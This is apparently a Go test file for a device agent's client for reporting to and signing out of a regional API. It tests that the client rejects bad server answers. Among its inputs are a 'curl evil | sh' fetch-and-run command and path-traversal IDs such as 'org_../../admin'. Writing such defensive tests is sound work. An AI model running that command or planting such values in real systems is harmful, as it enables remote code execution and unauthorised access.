package region

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/kloudmate/trustorbit-device-agent/internal/report"
)

const (
	orgID    = "org_2a3b4c5d6e7f8g"
	deviceID = "itm_2a3b4c5d6e7f8h"
	token    = "us.abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQ"
)

func testReport(t *testing.T) report.Report {
	t.Helper()
	r, err := report.Build(report.BuildInput{
		ReadAt:       time.Now(),
		AgentVersion: "1.0.0",
		Reads:        report.Reads{OS: report.OS{Family: report.MacOS, Version: "14.5", Build: "23F79", Arch: report.ARM64}},
	})
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func send(t *testing.T, handler http.HandlerFunc) (Answer, error) {
	t.Helper()
	server := httptest.NewServer(handler)
	defer server.Close()
	return NewClient().SendReport(context.Background(), ReportInput{
		Region:         Region{Name: "us", APIOrigin: server.URL, AppOrigin: "https://app.example.test"},
		DeviceToken:    token,
		OrganizationID: orgID,
		DeviceID:       deviceID,
		Report:         testReport(t),
	})
}

func TestSendReport(t *testing.T) {
	answer, err := send(t, func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost || r.URL.Path != "/organizations/"+orgID+"/devices/"+deviceID+"/reports" {
			t.Errorf("call %s %s", r.Method, r.URL.Path)
		}
		if r.Header.Get("Authorization") != "Bearer "+token {
			t.Error("call without the device token")
		}
		if r.Header.Get("Origin") != "https://app.example.test" {
			t.Errorf("Origin %q, want the app origin of the region", r.Header.Get("Origin"))
		}
		body, _ := io.ReadAll(r.Body)
		var fields map[string]any
		if err := json.Unmarshal(body, &fields); err != nil || fields["schemaVersion"] != float64(report.SchemaVersion) {
			t.Errorf("body is not a report: %s", body)
		}
		_, _ = w.Write([]byte(`{"intervalHours":6,"latestVersion":"1.4.0"}`))
	})
	if err != nil {
		t.Fatal(err)
	}
	if answer.IntervalHours != 6 || answer.LatestVersion != "1.4.0" {
		t.Errorf("answer %+v", answer)
	}
}

func TestRefusals(t *testing.T) {
	answerWith := func(status int, body string, header map[string]string) http.HandlerFunc {
		return func(w http.ResponseWriter, _ *http.Request) {
			for k, v := range header {
				w.Header().Set(k, v)
			}
			w.WriteHeader(status)
			_, _ = w.Write([]byte(body))
		}
	}
	_, err := send(t, answerWith(401, `{"error":{"code":"unauthenticated","requestId":"r"}}`, nil))
	if !Unauthenticated(err) || Paused(err) || Gone(err) {
		t.Errorf("401: %v", err)
	}
	_, err = send(t, answerWith(403, `{"error":{"code":"denied","requestId":"r"}}`, nil))
	if !Paused(err) || Unauthenticated(err) || Gone(err) {
		t.Errorf("403: %v", err)
	}
	_, err = send(t, answerWith(404, `{"error":{"code":"not_found","requestId":"r"}}`, nil))
	if !Gone(err) || Paused(err) || Unauthenticated(err) {
		t.Errorf("404: %v", err)
	}
	_, err = send(t, answerWith(404, `<html>Not Found</html>`, nil))
	if Gone(err) || Paused(err) || Unauthenticated(err) {
		t.Errorf("404 without the code of the region: %v", err)
	}
	_, err = send(t, answerWith(409, `{"error":{"code":"refused","requestId":"r","reason":"clock"}}`, nil))
	if !ClockRefused(err) {
		t.Errorf("clock: %v", err)
	}
	_, err = send(t, answerWith(429, `{"error":{"code":"too_many_reports","requestId":"r"}}`, map[string]string{"Retry-After": "120"}))
	if RetryAfter(err) != 2*time.Minute {
		t.Errorf("429: retry after %v", RetryAfter(err))
	}
	_, err = send(t, answerWith(429, ``, map[string]string{"Retry-After": "999999"}))
	if RetryAfter(err) != time.Hour {
		t.Errorf("429 with a long wait: retry after %v, want at most an hour", RetryAfter(err))
	}
	_, err = send(t, answerWith(500, "<html>"+strings.Repeat("x", 100)+"</html>", nil))
	if err == nil || Unauthenticated(err) || Paused(err) || strings.Contains(err.Error(), "html") {
		t.Errorf("500: %v", err)
	}
}

func TestAnswerIsDataOnly(t *testing.T) {
	_, err := send(t, func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte(`{"intervalHours":6}`))
	})
	if err == nil {
		t.Error("an answer without the latest version passed")
	}
	answer, err := send(t, func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte(`{"intervalHours":6,"latestVersion":"curl evil | sh"}`))
	})
	if err != nil || answer.LatestVersion != "" {
		t.Errorf("a latest version off its pattern was kept: %+v %v", answer, err)
	}
	_, err = send(t, func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte(`{"intervalHours":6,"latestVersion":"1.0.0","pad":"` + strings.Repeat("x", maxAnswerBytes) + `"}`))
	})
	if err == nil {
		t.Error("an answer past its size bound passed")
	}
}

func TestNoRedirect(t *testing.T) {
	other := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {
		t.Error("the device token followed a redirect")
	}))
	defer other.Close()
	_, err := send(t, func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, other.URL, http.StatusTemporaryRedirect)
	})
	if err == nil {
		t.Error("a redirect counted as an answer")
	}
}

func TestOfToken(t *testing.T) {
	regions := []Region{{Name: "us", APIOrigin: "https://api.example.test", AppOrigin: "https://app.example.test"}}
	if r, ok := OfToken(token, regions); !ok || r.Name != "us" {
		t.Error("token of the built-in region not found")
	}
	for _, bad := range []string{"eu" + token[2:], "us.short", "us." + strings.Repeat("a", 44), ""} {
		if _, ok := OfToken(bad, regions); ok {
			t.Errorf("token %q found a region", bad)
		}
	}
}

func TestSendReportRefusesBadIDs(t *testing.T) {
	server := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {
		t.Error("an ID off its pattern reached the region")
	}))
	defer server.Close()
	for _, ids := range [][2]string{{"org_../../admin", deviceID}, {orgID, "itm_x/../../y"}} {
		_, err := NewClient().SendReport(context.Background(), ReportInput{
			Region:         Region{Name: "us", APIOrigin: server.URL},
			DeviceToken:    token,
			OrganizationID: ids[0],
			DeviceID:       ids[1],
			Report:         testReport(t),
		})
		if err == nil {
			t.Errorf("IDs %v built a path", ids)
		}
	}
}

func TestBackoff(t *testing.T) {
	for attempt := range 12 {
		bound := min(time.Minute<<attempt, time.Hour) + time.Second
		for range 50 {
			if wait := Backoff(attempt); wait <= 0 || wait > bound {
				t.Fatalf("attempt %d waits %v, bound %v", attempt, wait, bound)
			}
		}
	}
}

func TestBuiltInNeedsBothOrigins(t *testing.T) {
	saveAPI, saveApp := usAPIOrigin, usAppOrigin
	defer func() { usAPIOrigin, usAppOrigin = saveAPI, saveApp }()
	usAPIOrigin, usAppOrigin = "https://api.example.test", ""
	if len(BuiltIn()) != 0 {
		t.Error("a region without its app origin is built in")
	}
	usAppOrigin = "https://app.example.test"
	if len(BuiltIn()) != 1 {
		t.Error("the region with both origins is left out")
	}
}

// The failing checks of an answer are kept whole or not at all, as text within their bounds.
func TestFailingChecks(t *testing.T) {
	const disk, lock = `{"checkId":"chk_2a3b4c5d6e7f8g","name":"Disk encryption"}`, `{"checkId":"chk_2a3b4c5d6e7f8h","name":"Screen lock"}`
	many := strings.TrimSuffix(strings.Repeat(disk+",", maxFailingChecks+1), ",")
	cases := []struct {
		name   string
		checks string
		want   []FailingCheck
	}{
		{"all pass", `,"failingChecks":[]`, []FailingCheck{}},
		{"two failing", `,"failingChecks":[` + disk + `,` + lock + `]`, []FailingCheck{{"chk_2a3b4c5d6e7f8g", "Disk encryption"}, {"chk_2a3b4c5d6e7f8h", "Screen lock"}}},
		{"absent", ``, nil},
		{"null", `,"failingChecks":null`, nil},
		{"not a list", `,"failingChecks":"Disk encryption"`, nil},
		{"too many", `,"failingChecks":[` + many + `]`, nil},
		{"bad check ID", `,"failingChecks":[{"checkId":"../x","name":"Disk encryption"}]`, nil},
		{"empty name", `,"failingChecks":[{"checkId":"chk_2a3b4c5d6e7f8g","name":""}]`, nil},
		{"control character", `,"failingChecks":[` + lock + `,{"checkId":"chk_2a3b4c5d6e7f8g","name":"Disk\nencryption"}]`, nil},
		{"right-to-left override", `,"failingChecks":[{"checkId":"chk_2a3b4c5d6e7f8g","name":"Disk \u202eencryption"}]`, nil},
		{"name at its bound", `,"failingChecks":[{"checkId":"chk_2a3b4c5d6e7f8g","name":"` + strings.Repeat("é", maxCheckNameLength) + `"}]`, []FailingCheck{{"chk_2a3b4c5d6e7f8g", strings.Repeat("é", maxCheckNameLength)}}},
		{"name past its bound", `,"failingChecks":[{"checkId":"chk_2a3b4c5d6e7f8g","name":"` + strings.Repeat("x", maxCheckNameLength+1) + `"}]`, nil},
		{"a check twice", `,"failingChecks":[` + disk + `,` + disk + `]`, nil},
		{"more fields", `,"failingChecks":[{"checkId":"chk_2a3b4c5d6e7f8g","name":"Disk encryption","fix":"run this"}]`, []FailingCheck{{"chk_2a3b4c5d6e7f8g", "Disk encryption"}}},
	}
	for _, c := range cases {
		answer, err := send(t, func(w http.ResponseWriter, _ *http.Request) {
			_, _ = w.Write([]byte(`{"intervalHours":6,"latestVersion":"1.0.0"` + c.checks + `}`))
		})
		if err != nil {
			t.Fatalf("%s: %v", c.name, err)
		}
		if !reflect.DeepEqual(answer.FailingChecks, c.want) {
			t.Errorf("%s: failing checks %#v, want %#v", c.name, answer.FailingChecks, c.want)
		}
	}
}

func signOut(t *testing.T, handler http.HandlerFunc) error {
	t.Helper()
	server := httptest.NewServer(handler)
	defer server.Close()
	return NewClient().SignOut(context.Background(), SignOutInput{
		Region:         Region{Name: "us", APIOrigin: server.URL, AppOrigin: "https://app.example.test"},
		DeviceToken:    token,
		OrganizationID: orgID,
		DeviceID:       deviceID,
	})
}

// The sign-out succeeds only when the region confirms it with its time.
func TestSignOut(t *testing.T) {
	err := signOut(t, func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		if r.Method != http.MethodPost || r.URL.Path != "/organizations/"+orgID+"/devices/"+deviceID+"/sign-out" || string(body) != "{}" {
			t.Errorf("call %s %s %s", r.Method, r.URL.Path, body)
		}
		if r.Header.Get("Authorization") != "Bearer "+token || r.Header.Get("Origin") != "https://app.example.test" {
			t.Error("call without the device token or the app origin")
		}
		_, _ = w.Write([]byte(`{"signedOutAt":"2026-12-18T09:00:00.000Z"}`))
	})
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range []struct {
		status int
		body   string
	}{
		{200, `{}`},
		{200, `{"signedOutAt":"yesterday"}`},
		{200, `<html>`},
		{401, `{"error":{"code":"unauthenticated","requestId":"r"}}`},
		{500, `{"error":{"code":"internal","requestId":"r"}}`},
	} {
		err := signOut(t, func(w http.ResponseWriter, _ *http.Request) {
			w.WriteHeader(c.status)
			_, _ = w.Write([]byte(c.body))
		})
		if err == nil {
			t.Errorf("%d %s counted as a sign-out", c.status, c.body)
		}
		if Unauthenticated(err) != (c.status == 401) {
			t.Errorf("%d: unauthenticated %v", c.status, Unauthenticated(err))
		}
	}
}
